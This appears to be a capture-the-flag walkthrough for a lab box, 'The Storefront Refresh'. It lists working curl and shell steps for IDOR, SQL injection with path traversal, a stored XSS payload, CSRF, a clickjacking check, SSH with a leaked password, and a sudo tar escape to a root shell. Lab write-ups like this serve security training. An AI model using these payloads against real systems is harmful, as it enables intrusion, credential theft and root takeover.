# Build Three: The Storefront Refresh — live walkthrough

Verified for real on 2026-12-17: provisioned a real instance through
`ctf-orchestrator` (`docker` backend) with a throwaway `team_secret`,
walked every stage via genuine exploitation (including a real stored
XSS payload that executes inside the box's own headless-Node admin
bot via jsdom — not simulated), and cross-checked all 10 flag values
against the platform's HMAC formula. **No bugs found; nothing
changed.**

## Full verified chain

```
docker run -d -e CTF_SECRET=<team_secret> -p 5000:5000 -p 22:22 ctf-boxes/palimpsest-intermediate-storefrontrefresh:latest
```

**Flags 1-3 — the undocumented Build One/Two refresher** (never
mentioned in this box's own README/STORY, confirmed still present and
scored):
```
curl http://<host>:5000/legacy/changelog_draft.txt           # Flag 1, info disclosure
curl http://<host>:5000/api/profile/2                        # Flag 2, IDOR -- also leaks admin_token and refresh_svc's SSH password
# Flag 3 needs SQLi chained into path traversal:
curl -G http://<host>:5000/search-receipts --data-urlencode \
  "q=%zzz' UNION SELECT 999,path,path FROM receipts-- "       # leaks /app/data/vendor_notes.txt
curl "http://<host>:5000/download?file=/app/data/vendor_notes.txt"   # Flag 3
```

**Flag 4 — stored XSS, genuinely executed** by the box's own
`/admin/run-review-bot` (real jsdom `runScripts: "dangerously"`, not a
shortcut): submit a review whose body copies the admin-only
`#admin-secret` div into the public `#exfil-slot` div, then trigger
the bot and read the result back:
```
curl -X POST http://<host>:5000/product/1/review \
  --data-urlencode "author=attacker" \
  --data-urlencode "body=<script>document.getElementById('exfil-slot').textContent=(document.getElementById('admin-secret')||{}).textContent||'none';</script>"
curl -X POST http://<host>:5000/admin/run-review-bot -b "admin_token=internal-review-admin-9f2c" -d "product_id=1"
curl http://<host>:5000/admin/bot-result -b "admin_token=internal-review-admin-9f2c"   # Flag 4
```
(`admin_token` value itself comes from Flag 2's IDOR response above —
a real attacker wouldn't have it hardcoded either.)

**Flag 5 — CSRF**, a state-changing action on a bare unauthenticated
GET with no token/Origin check (the bug itself; a forged `<img src>`
on an attacker page would trigger the identical request):
```
curl "http://<host>:5000/account/update-contact?email=attacker@evil.example"
```

**Flag 6 — clickjacking**, confirmed by the literal absence of
`X-Frame-Options`/`Content-Security-Policy: frame-ancestors` on a
sensitive admin action:
```
curl -I http://<host>:5000/admin/approve-migration -b "admin_token=internal-review-admin-9f2c"
# no X-Frame-Options / CSP frame-ancestors header anywhere in the response
curl http://<host>:5000/admin/approve-migration -b "admin_token=internal-review-admin-9f2c"   # Flag 6
```

**Flags 7 & 8** — SSH in with the password leaked via Flag 2's IDOR:
```
ssh refresh_svc@<host>   # password: Refresh2021!
cat user.txt    # Flag 7
cat notes.txt   # Flag 8 + the sudo/tar hint
sudo -l         # (ALL) NOPASSWD: /usr/bin/tar
```

**Flags 9 & 10** — GTFOBins `tar`, checkpoint-exec to a full root
shell:
```
sudo tar -cf /dev/null /var/log/palimpsest_ops.log --checkpoint=1 --checkpoint-action=exec=/bin/sh
id                               # uid=0(root)
cat /var/log/palimpsest_ops.log  # Flag 9
cat /root/root.txt               # Flag 10
```

All 10 values matched the independently-computed HMAC formula exactly.
